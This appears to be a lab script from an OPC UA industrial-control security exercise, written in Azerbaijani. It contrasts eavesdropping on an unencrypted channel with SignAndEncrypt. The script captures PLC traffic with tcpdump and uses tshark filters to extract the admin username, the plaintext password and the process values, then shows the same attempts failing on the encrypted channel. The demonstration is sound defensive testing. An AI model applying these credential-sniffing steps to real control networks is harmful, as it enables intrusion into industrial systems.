#!/usr/bin/env bash
# ADDIM 8: Trafikin dinlənməsi (eavesdropping) - şifrəsiz kanal vs SignAndEncrypt (Red Team testi 7)
source "$(dirname "${BASH_SOURCE[0]}")/_common.sh"

SNIF=opcua-lab-sniffer
T()  { docker run --rm -v "$PWD/captures:/captures" "$SNIF" "$@"; }
TS() { T tshark "$@" 2>&1 | grep -v 'Running as user' || true; }

capture_session() {  # ad  hədəf-konteyner  klient-arqumentləri...
  local name="$1" target="$2"; shift 2
  docker rm -f "sniff-$name" >/dev/null 2>&1 || true
  docker run -d --name "sniff-$name" --net "container:$target" --cap-add NET_RAW --cap-add NET_ADMIN \
    -v "$PWD/captures:/captures" "$SNIF" tcpdump -i eth0 -U -Z root -w "/captures/$name.pcap" 'tcp port 4840' >/dev/null
  sleep 2
  client "$@" >/dev/null || true
  sleep 1
  docker stop "sniff-$name" >/dev/null; docker rm "sniff-$name" >/dev/null
  T chmod a+rw "/captures/$name.pcap"
}

T sh -c 'rm -f /captures/*.pcap'

# ---------------------------------------------------------------- A: şifrəsiz
banner "ADDIM 8a: ŞİFRƏSİZ kanal (SecurityPolicy=None) - hücumçu trafiki dinləyir"
note "tcpdump serverin şəbəkə interfeysində trafiki yazır; klient 'admin' kimi daxil olub dəyərləri oxuyur və nasosu işə salır."
capture_session none opcua-plc-insecure lab_client.py --url opc.tcp://plc-insecure:4840 \
  --user admin --pw-env LAB_PW_INSECURE --write-node pump --value true
ok "trafik captures/none.pcap faylına yazıldı  ($(stat -c%s captures/none.pcap) bayt)"
echo
cmd "tshark -r captures/none.pcap -Y opcua            # paketlərin siyahısı (OPC UA protokolu avtomatik tanınır)"
TS -r /captures/none.pcap -Y opcua | head -n 18
echo "   ..."
echo
note "Hücumçu ActivateSession sorğusundan istifadəçi adı və parolu çıxarır:"
cmd "tshark -r captures/none.pcap -Y opcua.Password -T fields -e opcua.UserName -e opcua.Password"
LINE="$(TS -r /captures/none.pcap -Y opcua.Password -T fields -e opcua.UserName -e opcua.Password | head -n1)"
echo "$LINE"
HEX="$(echo "$LINE" | awk '{print $2}')"
cmd "echo $HEX | xxd -r -p       # hex -> mətn"
echo -n "$HEX" | docker run --rm -i "$SNIF" xxd -r -p; echo
echo -e "${R}   -> parol AÇIQ MƏTNLƏ ələ keçdi (EncryptionAlgorithm = Null)${N}"
echo
note "Hücumçu proses dəyərlərini də oxuyur (Double tipli dəyərlər: su səviyyəsi, temperatur, limit):"
cmd "tshark -r captures/none.pcap -Y opcua.Double -T fields -e frame.number -e opcua.Double"
TS -r /captures/none.pcap -Y opcua.Double -T fields -e frame.number -e opcua.Double | head -n 8
echo
note "Trafikdən oxunan mətnlər (düyün adları):"
cmd "strings -n 6 captures/none.pcap | grep -E 'Factory|username|admin'"
T sh -c "strings -n 6 /captures/none.pcap | grep -E 'Factory|username|admin' | head -n 10"

# ---------------------------------------------------------------- B: şifrələnmiş
banner "ADDIM 8b: ŞİFRƏLİ kanal (Aes256_Sha256_RsaPss / SignAndEncrypt) - eyni hücumçu"
capture_session secure opcua-plc-secure lab_client.py --url opc.tcp://plc-secure:4840 \
  --policy Aes256_Sha256_RsaPss --mode SignAndEncrypt --user operator --write-node pump --value false
ok "trafik captures/secure.pcap faylına yazıldı  ($(stat -c%s captures/secure.pcap) bayt)"
echo
cmd "tshark -r captures/secure.pcap -Y opcua"
TS -r /captures/secure.pcap -Y opcua | head -n 14
echo "   ..."
echo
note "Eyni çıxarma cəhdləri:"
cmd "tshark -r captures/secure.pcap -Y opcua.Password -T fields -e opcua.UserName -e opcua.Password"
R1="$(TS -r /captures/secure.pcap -Y opcua.Password -T fields -e opcua.UserName -e opcua.Password | head -n1)"
echo -e "${G}   [${R1:-boş}]  -> istifadəçi adı və parol OXUNMUR (mesaj şifrələnib)${N}"
cmd "tshark -r captures/secure.pcap -Y opcua.Double -T fields -e opcua.Double"
R2="$(TS -r /captures/secure.pcap -Y opcua.Double -T fields -e opcua.Double | head -n1)"
echo -e "${G}   [${R2:-boş}]  -> proses dəyərləri OXUNMUR${N}"
cmd "strings -n 6 captures/secure.pcap | grep -E 'Factory|username|operator'"
LEAK="$(T sh -c "strings -n 6 /captures/secure.pcap | grep -E 'Factory|username|operator' | head -n 5" || true)"
echo "$LEAK"
echo -e "${G}   (boş) -> düyün adları, istifadəçi adı görünmür. Yalnız əl sıxma (handshake) metadatası açıqdır:${N}"
cmd "strings -n 8 captures/secure.pcap | grep -E 'opcfoundation|urn:|opc.tcp'"
T sh -c "strings -n 8 /captures/secure.pcap | grep -E 'opcfoundation|urn:|opc.tcp' | sort -u | head -n 8"

# ---------------------------------------------------------------- nəticənin qeydi
banner "ADDIM 8c: Test 7 (Information Disclosure) - avtomatik qiymətləndirmə"
if [ -z "$R1" ] && [ -z "$R2" ] && [ -z "$LEAK" ]; then
  ok "şifrəli kanalda parol, istifadəçi adı və proses dəyərləri oxunmadı -> müdafiə işlədi"
  cmd "python scenarios.py record 7 PASS ..."
  client scenarios.py record 7 PASS "Şifrəsiz kanalda parol və dəyərlər oxundu, SignAndEncrypt kanalında oxunmadı" || true
else
  fail "şifrəli kanalda məlumat sızması aşkarlandı"
  client scenarios.py record 7 FAIL "SignAndEncrypt kanalında məlumat oxundu" || true
fi
